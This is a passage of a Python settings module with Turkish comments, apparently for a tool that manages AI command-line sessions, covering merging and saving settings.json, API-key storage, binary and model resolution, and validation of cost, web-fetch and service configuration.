            current[k] = normalize_ucli_services(v) if isinstance(v, list) and v else []    # [] = yerleşik listeye dön
        elif k == "stewards" and isinstance(v, dict):
            # İKİ seviye: {sid: {alan: değer}}. Tek seviye birleştirme diğer kimliklerin bloklarını EZERDİ
            # (kısmi güncelleme başka değnekçinin ayarını silerdi): kimlik başına alan alan birleşir,
            # boş değer alanı kaldırır, `{sid: None}` kimliği siler. Geçersiz kimlik (ve `default`) atlanır.
            from .steward import valid_custom_id  # leaf-döngüsü yok: steward.py settings'i import etmez
            cur = current.get("stewards")
            merged_st = {sk: dict(sv) for sk, sv in (cur.items() if isinstance(cur, dict) else []) if isinstance(sv, dict)}
            for sid, fields in v.items():
                sid = str(sid)
                if fields is None:
                    merged_st.pop(sid, None)
                    continue
                if not isinstance(fields, dict) or not valid_custom_id(sid):
                    continue
                target = dict(merged_st.get(sid) or {})
                for fk, fv in fields.items():
                    if isinstance(fv, (list, tuple)):
                        fv = ",".join(str(x) for x in fv if str(x).strip())
                    elif isinstance(fv, bool):
                        fv = "on" if fv else "off"
                    if fv is not None and fv != "":
                        target[str(fk)] = str(fv)
                    else:
                        target.pop(str(fk), None)
                merged_st[sid] = target
            current["stewards"] = merged_st
        elif k == "byok" and isinstance(v, dict):
            # {cli: {ENV_VAR: value}} — bir seviye daha derin merge, YUKARIDAKİ
            # düz {cli: value} deseninden farklı (byok_env_for()'un docstring'i
            # bu boşluğu zaten işaret ediyordu: çağıran ya TÜM byok'u göndermeli
            # ya da provider-bazlı merge'i kendisi yapmalıydı — artık burada).
            # Bir provider'a boş string verilen bir ENV_VAR o provider'ın
            # sözlüğünden kaldırılır; sözlük boşalırsa provider'ın kendisi de
            # kaldırılır (default_model/provider_bin'in "boş=otomatiğe dön"
            # semantiğiyle aynı).
            merged_byok = {ck: dict(cv) for ck, cv in (current.get("byok") or {}).items() if isinstance(cv, dict)}   # diskte dict olmayan iç değer kaydı düşürmesin (M8-2)
            for cli_name, envs in v.items():
                if not isinstance(envs, dict):
                    continue
                target = dict(merged_byok.get(cli_name) or {})
                for env_name, env_val in envs.items():
                    env_name = str(env_name)
                    if isinstance(env_val, bool):
                        continue    # `/api/settings` yanıtının bool maskesi ({ENV: true}) geri gelirse gerçek anahtar `"True"` ile ezilmesin
                    if not env_val:
                        target.pop(env_name, None)
                        continue
                    # Geçersiz bir isim (yukarıdaki BYOK_ENV_NAME_RE yorumuna
                    # bkz.) sessizce ATLANIR — save_settings'in geri kalanı gibi
                    # (bilinmeyen anahtar/tip toleransı) hata fırlatmak yerine.
                    if not is_safe_env_name(env_name):
                        continue
                    target[env_name] = str(env_val)
                if target:
                    merged_byok[str(cli_name)] = target
                else:
                    merged_byok.pop(str(cli_name), None)
            current["byok"] = merged_byok
        else:
            current[k] = v
    # mode=0o600: `byok` sırlar taşıyabiliyor (2026-09-24'e kadar bu satır
    # mode=None'dı — settings.json 664/world-readable kalmıştı, çok-kullanıcılı
    # bu makinede gerçek bir açık; sonraki YAZIMDA `os.replace` hedefi kaynağın
    # izniyle değiştirdiği için elle chmod GEREKMEDİ, tek satır yeterli).
    from . import statedocs
    statedocs.write_json("settings", SETTINGS_JSON, current, mode=0o600, writer=atomic_write_json)
    if old_services:
        _drop_service_keys(old_services - {d["id"] for d in normalize_ucli_services(current.get("ucli_services"))})
    return current


def _drop_service_keys(removed: set) -> None:
    """Ayardan kaldırılan ucli hizmetinin `ucli_key_<hizmet>` dosyasını sil (sahip q20261128_174309_32e6 (a): sır diskte
    kalmasın; hizmet geri eklenirse anahtar `byok`tan yeniden yazılır). Yalnız bu `settings.json`un dizinindeki dosya;
    ortak kök yalnız bu örnek oraya yazabiliyorsa (TBD#412 b) ve ayar dosyası canlı dizindeyse."""
    from .paths import shared_write_allowed, ucli_key_file
    own = os.path.dirname(os.path.abspath(SETTINGS_JSON))
    for sid in sorted(removed):
        path = ucli_key_file(sid)
        if os.path.dirname(path) != own or not shared_write_allowed(path):
            path = os.path.join(own, os.path.basename(path))
        try:
            os.remove(path)
        except FileNotFoundError:
            pass
        except OSError as e:
            from .diaglog import diag_log
            diag_log("ucli_service_key_remove_failed", service=sid, error=e.__class__.__name__)


def resolved_binary(cli_name: str) -> str:
    """Bir provider'ın çalıştırılabilir yolu — sırayla: Ayarlar'daki elle-girilmiş
    override (`provider_bin[cli_name]`, PATH'e HİÇ dokunmadan tam yol) → `shutil.which`
    (normal PATH araması) → bare isim (eski davranış, `spawn_session`'ın kendisi
    zaten `Popen`'ı PATH üzerinden çözecek). Her provider'ın kendi `shutil.which(NAME)
    or NAME` satırının yerine geçer — DRY + üçünde de aynı override mantığı."""
    raw = (load_settings().get("provider_bin") or {}).get(cli_name)
    override = raw.strip() if isinstance(raw, str) else ""      # elle düzenlenmiş metin olmayan değer yok sayılır
    if override:
        # `~` genişletilir; var olmayan/çalıştırılamayan override spawn'ı bozmasın diye atlanıp PATH araması denenir.
        path = os.path.expanduser(override)
        if os.path.isfile(path) and os.access(path, os.X_OK):
            return path
    found = shutil.which(cli_name)
    if found:
        return found
    # PATH'te yoksa (node_b panel servisi: PATH'e symlink istenmedi) bilinen kurulum konumları: npm kurulumu `~/cc/node_modules/...`
    # ve kullanıcı bin dizinleri. Oturumlar kabuk PATH'iyle açılır, panel servisi o PATH'e sahip değildir.
    for cand in _KNOWN_BINARY_PATHS.get(cli_name, ()):
        path = os.path.expanduser(cand)
        if os.path.isfile(path) and os.access(path, os.X_OK):
            return path
    return cli_name


_KNOWN_BINARY_PATHS = {
    "claude": (
        "~/cc/node_modules/@anthropic-ai/claude-code/bin/claude.exe",
        "~/cc/node_modules/.bin/claude",
        "~/.local/bin/claude",
        "~/.claude/local/claude",
        "~/.npm-global/bin/claude",
        "/usr/local/bin/claude",
    ),
}


def default_model_for(provider: "CliProvider") -> str:
    """Bir provider için etkin varsayılan model — `default_handover_effort`'un
    (handover.py) model karşılığı, AYNI önceliklendirme: Ayarlar'daki override
    VARSA ve hâlâ bu provider'ın `model_choices()` listesinde GEÇERLİYSE o
    kullanılır (liste zamanla değişebilir — ör. bir model emekliye ayrılırsa
    settings.json'daki eski değer sessizce STALE kalabilir, bu yüzden körü
    körüne güvenilmez); yoksa provider'ın kendi ilk seçeneğine düşülür.

    Sadece "hiç model yok" (yeni session / bilinmeyen fallback) durumunda
    çağrılmalı — var olan bir session'ın kendi modelini (session.model,
    info["model"], models.tsv kaydı, ...) KORUMAK istisnasız önceliklidir,
    bu fonksiyon o zincirin EN SONUNDAKİ halka. Bir restart/respawn'da
    STORED bir değer VARKEN de provider'a-özel tazeleme için bkz.
    `resolved_model_for`."""
    choices = provider.model_choices()
    override = (load_settings().get("default_model") or {}).get(provider.name) or ""
    if override in choices:
        return override
    # Ayarlarda kayıt yoksa provider'ın tercihi (claude: en yeni Sonnet); o da yoksa listenin ilki.
    # Eskiden doğrudan `choices[0]` idi: claude'un sıralı listesinde bu ALFABETİK ilk = `claude-fable-5-1`
    # (yeni oturumlar en pahalı kademede açılıyordu, 2026-10-19'da fark edildi).
    preferred = provider.preferred_default_model()
    # Seçeneği olmayan provider (ör. uzak host'ta modeli listelenemeyen CLI) boş döner: `choices[0]` /api/status'u 500'lerdi.
    return preferred if preferred in choices else (choices[0] if choices else "")


def default_effort_for(provider: "CliProvider") -> str:
    """Bir provider için etkin varsayılan effort — `default_model_for`un effort karşılığı: Ayarlar'daki
    `default_effort[cli]` VARSA ve provider'ın seviye listesinde geçerliyse o, yoksa `provider.default_effort()`.
    Yalnız "effort verilmedi" durumunda çağrılmalı: var olan bir oturumun kendi effort'unu KORUMAK önceliklidir."""
    levels = provider.effort_levels()
    override = (load_settings().get("default_effort") or {}).get(provider.name) or ""
    return override if override in levels else provider.default_effort()


def resolved_model_for(provider: "CliProvider", stored: str) -> str:
    """Restart/respawn yollarının (`rc.py`, `web.py::_start`/`_new_chat`/`_adopt`)
    `stored` (models.tsv kaydı / önceki instance'ın `model` alanı / canlı
    proc'un argv'si) değerini çözmesi — `default_model_for`'un "var olanı
    istisnasız koru" politikasına, provider'ın kendi `refresh_stored_model()`
    kuralı kadar istisna. TODO.md 2026-10-08, kullanıcı: "restartlar da sonet
    5.5 gelmiyor, en son sonet default olmali": `models.tsv`'nin yazıcısı yok,
    bir kere yazılan sonnet id'si sonsuza dek donuk kalıyordu (4 call site'ta
    AYNI kopya desen).

    `stored` boşsa hiç kayıt yok demektir: davranış `default_model_for` ile
    BİREBİR aynı. Doluysa karar provider'a bırakılır — varsayılan no-op, sadece
    claude sonnet pinlerini tazeliyor. Bu yüzden genel varsayılan override'ı
    (bu makinede fable) tazeleme yoluna HİÇ karışmaz."""
    if not stored:
        return default_model_for(provider)
    return provider.refresh_stored_model(stored)


def byok_env_for(cli_name: str) -> Dict[str, str]:
    """`settings.json`'ın `byok[cli_name]` alanı — bkz. DEFAULT_SETTINGS'teki
    `byok` yorumu. Provider'ların `env_overrides()`'ı bunu kendi COPS_NAME'ine
    EK olarak döndürür (`spawn.py` ikisini de aynı şekilde, sırayla `env
    KEY=VAL ...` olarak komut satırına gömer — bkz. o dosyanın yorumu, tek bir
    anahtara özel bir varsayım YOK).

    Bozuk/eksik veri asla fırlatmaz: `cli_name` altında ne varsa (dict değilse
    dahi) `{}`'e düşer, iç değerler `str()`'e zorlanır (settings.json elle
    düzenlenebiliyor — bir sayı/bool/liste yazılmışsa `env KEY=VAL` gömme adımı
    yine de bir `str` bekler).

    `save_settings()` artık `byok` için de alan-bazlı merge yapıyor (2026-09-24,
    `default_model`/`provider_bin`'in düz `{cli: str}`'inden FARKLI, bir seviye
    daha derin `{cli: {env: val}}` merge'i — Ayarlar UI'ının bir provider'ın TEK
    bir ENV_VAR'ını, diğerlerine/diğer provider'lara dokunmadan güncelleyebilmesi
    için) — bu fonksiyon SADECE okuma tarafı, o merge'den bağımsız."""
    raw = (load_settings().get("byok") or {}).get(cli_name)
    if not isinstance(raw, dict):
        return {}
    return {str(k): str(v) for k, v in raw.items() if v}


def ucli_limit_overrides() -> Dict[str, int]:
    """`settings.json`'ın `ucli_limits` alanı — bkz. DEFAULT_SETTINGS'teki yorum.
    `providers/ucli_provider.py`'nin `_EFFORT_LIMITS[effort]`'inin (medium/high
    preset'i) ÜSTÜNE merge edilecek, SADECE geçerli (pozitif tam sayıya
    çevrilebilen) alanları içeren bir dict döner. Eksik/boş/negatif/sayısal-
    olmayan bir değer sessizce ATLANIR (asla fırlatmaz, `byok_env_for` ile aynı
    tolerans — settings.json elle düzenlenebiliyor); atlanan alan preset'in
    kendi varsayılanında kalır (`request_timeout_secs`te preset yok, provider'ın
    kendi sabiti)."""
    raw = load_settings().get("ucli_limits") or {}
    if not isinstance(raw, dict):
        return {}
    out: Dict[str, int] = {}
    for key in ("max_steps", "max_context_kib", "max_tool_calls", "max_output_tokens", "request_timeout_secs", "max_history_kib"):
        try:
            n = int(str(raw.get(key)).strip())
        except (TypeError, ValueError):
            continue
        if n > 0:
            out[key] = n
    return out


USAGE_WARN_DEFAULTS = {"amber": 1_000_000, "red": 3_000_000}


def ucli_usage_warn_thresholds() -> Tuple[int, int]:
    """(amber, kırmızı) kota-eşdeğeri token eşikleri (bkz. `ucli_usage_warn` yorumu). 0 = o kademe kapalı. Pozitif
    tam sayı = eşik, `off` sözcükleri ya da "0" = kapalı, boş/eksik/geçersiz = varsayılan. Asla fırlatmaz."""
    raw = load_settings().get("ucli_usage_warn") or {}
    if not isinstance(raw, dict):
        raw = {}
    out = []
    for key in ("amber", "red"):
        text = str(raw.get(key) if raw.get(key) is not None else "").strip().lower().replace("_", "").replace(",", "")
        if text in _OFF_WORDS:
            out.append(0)
            continue
        try:
            n = int(text)
        except ValueError:
            n = 0
        out.append(n if n > 0 else USAGE_WARN_DEFAULTS[key])
    return out[0], out[1]


def routing_guidance_enabled() -> bool:
    """`routing_guidance` (bkz. DEFAULT_SETTINGS) açık mı: `tunnel_watch_enabled` ile AYNI kural (varsayılan AÇIK,
    `_OFF_WORDS` kapatır). Asla fırlatmaz."""
    value = load_settings().get("routing_guidance")
    return ("on" if value is None else str(value)).strip().lower() not in _OFF_WORDS


def tunnel_watch_enabled() -> bool:
    """`tunnel_watch` (bkz. DEFAULT_SETTINGS) açık mı: varsayılan AÇIK, `_OFF_WORDS` kapatır, boş/tanınmayan değer açık sayılır.
    `data/run-tunnel.sh` AYNI kuralı kendi okur (bash); bu işlev Python tarafının tek tanımıdır. Asla fırlatmaz."""
    value = load_settings().get("tunnel_watch")
    return ("on" if value is None else str(value)).strip().lower() not in _OFF_WORDS


_REASONING_LEVELS = ("low", "medium", "high", "max")


def ucli_reasoning_mode() -> str:
    """`ucli_limits.reasoning_effort` (2026-10-17): ucli'ye `--effort` geçirme kipi. "auto" (boş/eksik/geçersiz:
    oturumun effort ön ayarı, medium/high, aynı adla geçer), "off" (hiç geçirme = bugüne dek ki davranış; kalite
    sorunu çıkarsa tek ayarla geri dönüş) ya da low/medium/high/max (tüm oturumlara o seviye). Model desteği
    ayrıca ve her kipte `providers/ucli_provider.py`de denetlenir. Asla fırlatmaz (settings.json elle düzenlenebiliyor)."""
    raw = load_settings().get("ucli_limits") or {}
    if not isinstance(raw, dict):
        return "auto"
    value = str(raw.get("reasoning_effort") or "").strip().lower()
    if value in _OFF_WORDS:
        return "off"
    return value if value in _REASONING_LEVELS else "auto"


_ON_WORDS = frozenset({"on", "1", "true", "yes", "y", "evet", "acik", "açık", "enabled"})
# `--stream`in varsayılanı (2026-10-18, karar kullanıcıdan bana devredildi): AÇIK. Gerekçe ve ölçüm: TODO.md 2026-10-18 (3)
# (7/7 Evren modeli düz ve araç çağrılı akışı doğru tamamladı, usage sayacı bozulmadı, gerçek Wi-Fi dalgalanmasında akış
# kırılmadı; bedel: cevap terminalde iki kez görünür, akış yarıda kesilirse çağrı yeniden denenmez). Geri dönüş:
# Ayarlar > model > "yanıt akışı" ya da `ucli_limits.stream=off`; yalnız YENİ oturumlara uygulanır.
UCLI_STREAM_DEFAULT = True


def ucli_stream_enabled() -> bool:
    """`ucli_limits.stream` (2026-10-18): ucli'ye `--stream` geçirilsin mi. `_ON_WORDS` açar, `_OFF_WORDS` kapatır,
    boş/eksik/tanınmayan değer `UCLI_STREAM_DEFAULT`. İkilinin bayrağı tanıması ayrıca ve her durumda
    `providers/ucli_provider.py`de denetlenir. Asla fırlatmaz (settings.json elle düzenlenebiliyor)."""
    raw = load_settings().get("ucli_limits") or {}
    if not isinstance(raw, dict):
        return UCLI_STREAM_DEFAULT
    value = str(raw.get("stream") or "").strip().lower()
    if value in _OFF_WORDS:
        return False
    if value in _ON_WORDS:
        return True
    return UCLI_STREAM_DEFAULT


UCLI_SHOW_REASONING_DEFAULT = False


def ucli_show_reasoning_enabled() -> bool:
    """`ucli_limits.show_reasoning` (opt-in, VARSAYILAN KAPALI): ucli'ye `--show-reasoning` geçirilsin mi (modelin akıl yürütme
    parçaları pane'in stderr'ine basılır; stdout sözleşmesi ve yazma izni değişmez, web_review.py'deki `live_flags` ile aynı bayrak).
    Terminalde uzun akıl yürütme dökümü çıkabildiği için açık değil; yalnız YENİ oturumlara uygulanır. Bayrağı ikili tanımıyorsa
    `providers/ucli_provider.py` komuta KOYMAZ. Asla fırlatmaz."""
    raw = load_settings().get("ucli_limits") or {}
    if not isinstance(raw, dict):
        return UCLI_SHOW_REASONING_DEFAULT
    value = str(raw.get("show_reasoning") or "").strip().lower()
    if value in _ON_WORDS:
        return True
    if value in _OFF_WORDS:
        return False
    return UCLI_SHOW_REASONING_DEFAULT


UCLI_STATE_DIR_DEFAULT = False


def ucli_state_dir_enabled() -> bool:
    """`ucli_limits.state_dir` (2026-10-24, opt-in): ucli'ye `--state-dir` geçirilsin mi (oturum jsonl/durum dosyası depo DIŞINDA
    `~/.claude/claudeops/ucli-state/<kök>/`). VARSAYILAN KAPALI: açıkken okuyucular (`ucli_client.chat_session_dirs`) yeni dizin
    + eski `<kök>/.ucli/chat`e BAKAR, ama geçmişi eski dizinde olan bir oturum eski dizinle açılır (bkz. `_state_dir_args`).
    Asla fırlatmaz."""
    raw = load_settings().get("ucli_limits") or {}
    if not isinstance(raw, dict):
        return UCLI_STATE_DIR_DEFAULT
    value = str(raw.get("state_dir") or "").strip().lower()
    if value in _OFF_WORDS:
        return False
    if value in _ON_WORDS:
        return True
    return UCLI_STATE_DIR_DEFAULT


# Tam host adı: etiketler [a-z0-9-], tire uçta olmaz, toplam <= 253. Joker (`*.org`),
# şema (`https://`), yol, port ve boşluk YOK: ucli `--allow-fetch-domain`i "tam host
# adı eşleşmesi, büyük/küçük harf duyarsız, joker yok" diye tanımlıyor.
_HOST_RE = re.compile(r"^(?=.{1,253}$)[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?(?:\.[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?)*$")
_MAX_FETCH_DOMAINS = 64


def _valid_http_url(url: str) -> bool:
    """http(s) şeması + host adı olan, boşluk/denetim karakteri içermeyen bir adres.
    (Kimlik bilgisi ya da sorgu parçaları engellenmez: operatör kendi arka ucunu yazıyor.)"""
    if not url or any(c.isspace() or ord(c) < 32 or ord(c) == 127 for c in url):
        return False
    try:
        parts = urllib.parse.urlsplit(url)
        parts.port   # geçersiz port burada ValueError fırlatır
    except ValueError:
        return False
    return parts.scheme in ("http", "https") and bool(parts.hostname)


_OFF_WORDS = frozenset({"off", "0", "false", "no", "n", "hayir", "hayır", "kapali", "kapalı", "disabled", "none"})


UZAKGOZ_DEFAULT_DIR = "~/work/projects/tmp/uzakgoz"


def _daemon_config(key: str, default_dir: str) -> Dict[str, Any]:
    """Ayrı repodaki yerel daemon ayarı ({dir, bin, port}), DOĞRULANMIŞ: `dir` (içinde Cargo.toml olan kaynak dizini; boşsa
    `default_dir`, o da yoksa ""), `bin` (çalıştırılabilir dosya ya da ""), `port` (1024-65535 ya da None). Geçersiz/eksik değer
    sessizce atlanır, asla fırlatmaz (settings.json elle düzenlenebilir)."""
    raw = load_settings().get(key) or {}
    if not isinstance(raw, dict):
        raw = {}
    out: Dict[str, Any] = {"dir": "", "bin": "", "port": None}
    d = os.path.expanduser(str(raw.get("dir") or "").strip() or default_dir)
    if os.path.isfile(os.path.join(d, "Cargo.toml")):
        out["dir"] = d
    b = os.path.expanduser(str(raw.get("bin") or "").strip())
    if b and os.path.isfile(b) and os.access(b, os.X_OK):
        out["bin"] = b
    try:
        n = int(str(raw.get("port") or "").strip())
        if 1024 <= n <= 65535:
            out["port"] = n
    except ValueError:
        pass
    return out


def uzakgoz_config() -> Dict[str, Any]:
    """`uzakgoz` ayarı (uzak masaüstü daemon'u): bkz. `_daemon_config`."""
    return _daemon_config("uzakgoz", UZAKGOZ_DEFAULT_DIR)


DERBENT_DEFAULT_DIR = "~/work/projects/tmp/derbent"


def derbent_config() -> Dict[str, Any]:
    """`derbent` ayarı (uygulama geçidi, ayrı repo; yönetim API'si): `port` = yönetim API portu. Yalnız doğrulayıcı;
    süreci yöneten kod enterprise'dadır (docs/derbent-integration-plan.md C1)."""
    return _daemon_config("derbent", DERBENT_DEFAULT_DIR)


def reader_config() -> Dict[str, str]:
    """`reader` ayarı, DOĞRULANMIŞ: `dir` = içinde index.html olan dizin (gerçek yol); geçersiz/eksik = "" (özellik kapalı), asla fırlatmaz."""
    raw = load_settings().get("reader") or {}
    if not isinstance(raw, dict):
        raw = {}
    d = os.path.expanduser(str(raw.get("dir") or "").strip())
    if d:
        d = os.path.realpath(d)
        if os.path.isfile(os.path.join(d, "index.html")):
            return {"dir": d}
    return {"dir": ""}


DEFAULT_UCLI_SERVICES = [
    {"id": "evren", "label": "Evren", "wire": "", "endpoint": "", "env": "UCLI_API_KEY", "models": []},
    {"id": "claude", "label": "Claude (Anthropic)", "wire": "anthropic-messages", "endpoint": "https://api.anthropic.com/v1",
     "env": "ANTHROPIC_API_KEY", "models": ["claude-sonnet-5-5", "claude-opus-5-5", "claude-haiku-5-5", "claude-fable-5-1"],
     # effort listesi MODELE bağlı: anahtar = model kimliğinde geçen parça (en uzun eşleşen kazanır), değer = geçerli seviyeler
     # ([] = bu modelde effort yok, seçici gizlenir). VARSAYIM (canlı doğrulanmadı, Ayarlar'dan düzeltilebilir): haiku effort
     # almaz, sonnet max'sız, opus/fable max'lı.
     "efforts": {"haiku": [], "sonnet": ["low", "medium", "high"], "opus": ["low", "medium", "high", "max"],
                 "fable": ["low", "medium", "high", "max"]}},
    {"id": "grok", "label": "Grok (xAI)", "wire": "", "endpoint": "https://api.x.ai/v1", "env": "XAI_API_KEY", "models": []},
    {"id": "openrouter", "label": "OpenRouter", "wire": "", "endpoint": "https://openrouter.ai/api/v1",
     "env": "OPENROUTER_API_KEY", "models": []},
    {"id": "groq", "label": "Groq (groq.com)", "wire": "", "endpoint": "https://api.groq.com/openai/v1",
     "env": "GROQ_API_KEY", "models": []},
]
UCLI_REASONING_LEVELS = ("low", "medium", "high", "max")      # ucli `--effort` değerleri
_SVC_ID_RE = re.compile(r"^[a-z][a-z0-9_-]{1,19}$")
_SVC_ENV_RE = re.compile(r"^[A-Z][A-Z0-9_]{2,39}$")


def normalize_ucli_services(raw: Any) -> list:
    """Ham liste -> doğrulanmış hizmet listesi (geçersiz girdiler sessizce atılır, asla fırlatmaz). `evren` HER ZAMAN vardır
    (silinemez; yoksa yerleşik başa eklenir). Boş/geçersiz giriş = yerleşik liste."""
    import copy
    if not isinstance(raw, list) or not raw:
        return copy.deepcopy(DEFAULT_UCLI_SERVICES)
    out, seen = [], set()
    for r in raw:
        if not isinstance(r, dict):
            continue
        sid = str(r.get("id") or "").strip().lower()
        env = str(r.get("env") or "").strip()
        wire = str(r.get("wire") or "").strip()
        ep = str(r.get("endpoint") or "").strip().rstrip("/")
        if not _SVC_ID_RE.match(sid) or sid in seen or not _SVC_ENV_RE.match(env) or wire not in ("", "anthropic-messages"):
            continue
        if ep and not re.fullmatch(r"https?://[^\s]+", ep):
            continue
        if not ep and sid != "evren":        # yalnız Evren'in uç noktası `ucli_endpoint` ayarından gelir
            continue
        models = r.get("models")
        if isinstance(models, str):
            models = models.replace("\n", ",").split(",")
        if not isinstance(models, (list, tuple)):    # elle düzenlenmiş sayı/sözlük yok sayılır (TBD#374 S8)
            models = []
        models = list(dict.fromkeys(str(m).strip()[:80] for m in models if str(m).strip()))[:60]
        efforts: Dict[str, list] = {}
        raw_eff = r.get("efforts")
        if isinstance(raw_eff, dict):
            for ek, ev in list(raw_eff.items())[:20]:
                ek = str(ek).strip().lower()[:40]
                if ek and isinstance(ev, (list, tuple)):
                    efforts[ek] = [x for x in dict.fromkeys(str(v).strip() for v in ev) if x in UCLI_REASONING_LEVELS]
        seen.add(sid)
        out.append({"id": sid, "label": (str(r.get("label") or "").strip() or sid)[:40], "wire": wire,
                    "endpoint": ep, "env": env, "models": models, "efforts": efforts})
    if "evren" not in seen:
        out.insert(0, copy.deepcopy(DEFAULT_UCLI_SERVICES[0]))
    return out


def ucli_services() -> list:
    return normalize_ucli_services(load_settings().get("ucli_services"))


def ucli_cost_config() -> Dict[str, Any]:
    """`ucli_cost` ayarı -> {"daily_cap_usd": float (0 = tavan yok), "cache_ttl": "5m"|"1h"}. Bozuk/negatif/sonsuz değer
    güvenli varsayılana (tavan yok, 1h) düşer, asla fırlatmaz."""
    raw = load_settings().get("ucli_cost")
    raw = raw if isinstance(raw, dict) else {}
    try:
        cap = float(str(raw.get("daily_cap_usd") or "0").replace(",", "."))
    except ValueError:
        cap = 0.0
    if not (cap > 0) or cap == float("inf") or cap != cap:
        cap = 0.0
    try:
        credit = float(str(raw.get("credit_total_usd") or "0").replace(",", "."))
    except ValueError:
        credit = 0.0
    if not (credit > 0) or credit == float("inf") or credit != credit:
        credit = 0.0                # boş/0/bozuk = toplam kredi gösterilmez
    ttl = str(raw.get("cache_ttl") or "").strip().lower()
    # kredi dönemi (22 Kas, sahip: 162 USD, 10 gün): YYYY-MM-DD; bozuk/boş = yok (harcama tüm geçmişten, kalan gün hesaplanmaz)
    dates = {}
    for k in ("credit_since", "credit_until"):
        v = str(raw.get(k) or "").strip()
        dates[k] = v if re.match(r"^\d{4}-\d{2}-\d{2}$", v) else ""
    return {"daily_cap_usd": cap, "cache_ttl": ttl if ttl in ("5m", "1h") else "1h", "credit_total_usd": credit, **dates}


def _ucli_cap_problem() -> str:
    """Günlük USD tavanı güvenle OKUNAMIYORSA nedeni, aksi "" (TBD#397 soru 1). `ucli_cost_config` bozuk belgeyi/değeri
    "tavan yok" yapar; başlatma kapısı bunu izin saymasın diye dosyayı ayrıca okur. Dosyanın, bloğun ya da anahtarın
    olmaması, boş değer ve 0 "tavan yok"tur."""
    try:
        fd = os.open(str(SETTINGS_JSON), os.O_RDONLY | os.O_NONBLOCK)      # FIFO açılışta bloklamasın
        try:
            if not stat.S_ISREG(os.fstat(fd).st_mode):
                raise OSError("normal dosya değil")
            with os.fdopen(fd, "rb", closefd=False) as f:
                stored = json.loads(f.read().decode("utf-8"))
        finally:
            os.close(fd)
    except FileNotFoundError:
        return ""
    except (OSError, ValueError, RecursionError):
        return "settings.json okunamadı ya da bozuk"
    if not isinstance(stored, dict):
        return "settings.json okunamadı ya da bozuk"
    block = stored.get("ucli_cost")
    if block is None or block == "":
        return ""
    if not isinstance(block, dict):
        return "ucli_cost ayarı geçersiz"
    raw = block.get("daily_cap_usd")
    if raw is None or (isinstance(raw, str) and not raw.strip()):
        return ""
    if isinstance(raw, (int, float, str)) and not isinstance(raw, bool):
        try:
            if 0 <= float(str(raw).replace(",", ".")) < float("inf"):
                return ""
        except ValueError:
            pass
    return "ucli_cost.daily_cap_usd geçersiz"


def ucli_script_mode() -> str:
    """`settings.json`'ın `ucli_script.mode` alanı — bkz. DEFAULT_SETTINGS'teki yorum. `"read"` ya da `"full"`;
    boş/eksik/`off`/tanınmayan/bozuk her şey `""` (KAPALI). Asla fırlatmaz (settings.json elle düzenlenebiliyor)."""
    raw = load_settings().get("ucli_script")
    if not isinstance(raw, dict):
        return ""
    mode = str(raw.get("mode") or "").strip().lower()
    return mode if mode in ("read", "full") else ""


def ucli_endpoint() -> str:
    """`ucli_endpoint` ayarı (bkz. DEFAULT_SETTINGS): geçerli bir http(s) adresiyse sonundaki `/` atılmış hali, aksi halde
    "" (çağıran Evren varsayılanına düşer). Bozuk elle girilmiş değer sessizce yok sayılır, asla fırlatmaz."""
    url = str(load_settings().get("ucli_endpoint") or "").strip().rstrip("/")
    return url if url and _valid_http_url(url) else ""


def ucli_web_config() -> Dict[str, Any]:
    """`settings.json`'ın `ucli_web` alanı — bkz. DEFAULT_SETTINGS'teki yorum. Yalnız
    GEÇERLİ parçaları içeren bir dict döner. Anahtarlar: `search_url` + `search_flavor`
    ("searxng"; ikisi birlikte ya da hiç) YA DA `search_docker: True` (arama adresi boşken ve
    otomatik kapatılmamışken: claudeops'un yönettiği yerel SearXNG, bkz. `searxng.py`; VARSAYILAN),
    `allow_fetch_domains` (tekrarsız, küçük harfli, geçerli host adları listesi).
    Geçersiz/eksik bir parça sessizce ATLANIR ve o yetenek KAPALI kalır (asla fırlatmaz,
    `ucli_limit_overrides`la aynı tolerans; settings.json elle düzenlenebiliyor): bozuk
    bir adres web'i yanlış yere AÇMAZ, kapalı bırakır; dolu ama geçersiz `search_url` otomatik
    docker'a da DÜŞMEZ (operatör belirli bir arka uç istemişti)."""
    raw = load_settings().get("ucli_web") or {}
    if not isinstance(raw, dict):
        raw = {}
    out: Dict[str, Any] = {}
    url = str(raw.get("search_url") or "").strip()
    flavor = str(raw.get("search_flavor") or "").strip().lower() or "searxng"
    if url and flavor == "searxng" and _valid_http_url(url):
        out["search_url"] = url
        out["search_flavor"] = "searxng"
    elif not url:
        mode = raw.get("search_docker")
        if str("" if mode is None else mode).strip().lower() not in _OFF_WORDS:
            out["search_docker"] = True
    doms = raw.get("allow_fetch_domains")
    text = ",".join(str(x) for x in doms) if isinstance(doms, (list, tuple)) else str(doms or "")
    domains: list = []
    for tok in re.split(r"[,\s]+", text.lower()):
        if tok and _HOST_RE.match(tok) and tok not in domains:
            domains.append(tok)
            if len(domains) >= _MAX_FETCH_DOMAINS:
                break
    if domains:
        out["allow_fetch_domains"] = domains
    return out


def steward_ids() -> list:
    """`["default"] + sorted(geçerli stewards anahtarları)`. Geçersiz/rezerve anahtarlar (elle düzenlenmiş
    dosyada) yok sayılır; asla fırlatmaz."""
    from .steward import valid_custom_id
    st = load_settings().get("stewards")
    ids = sorted(k for k, v in (st.items() if isinstance(st, dict) else []) if isinstance(v, dict) and valid_custom_id(k))
    return ["default"] + ids


def steward_config(sid: str = "default") -> "Config":
    """`settings.json`'ın `steward` (default) / `stewards.<sid>` alanı → `steward.Config` (tip-güvenli; bozuk/eksik
    alan varsayılanda kalır, alan değerleri asla fırlatmaz). `default`: bugünkü davranış birebir (`steward` bloğu).
    Diğer kimlikler: `Config()` varsayılanları + `stewards.<sid>` + makine geneli anahtarlar (`steward.MACHINE_KEYS`)
    `steward` bloğundan (kimlik bloğundakiler yok sayılır); `brain_name` kimlikten TÜRETİLİR. Geçersiz kimlikte
    `ValueError` (sessizce `default`a düşmek başka değnekçinin ayarını okutur).
    `history_warn_at` genel ayardan gelir (Terminal sayacı/"dikkat gerekenleri seç" ile AYNI
    eşik: değnekçi de aynı sayıda handover'a sokar). `enabled`: on/1/true/yes/evet AÇIK, geri kalanı KAPALI."""
    from .steward import MACHINE_KEYS, MODES, ROLES, Config, brain_name_for, valid_steward_id  # leaf-döngüsü yok: steward.py settings'i import etmez
    if not valid_steward_id(sid):
        raise ValueError(f"geçersiz değnekçi kimliği: {sid!r}")
    s = load_settings()
    base = s.get("steward") or {}
    if not isinstance(base, dict):
        base = {}
    cfg = Config(sid=sid)
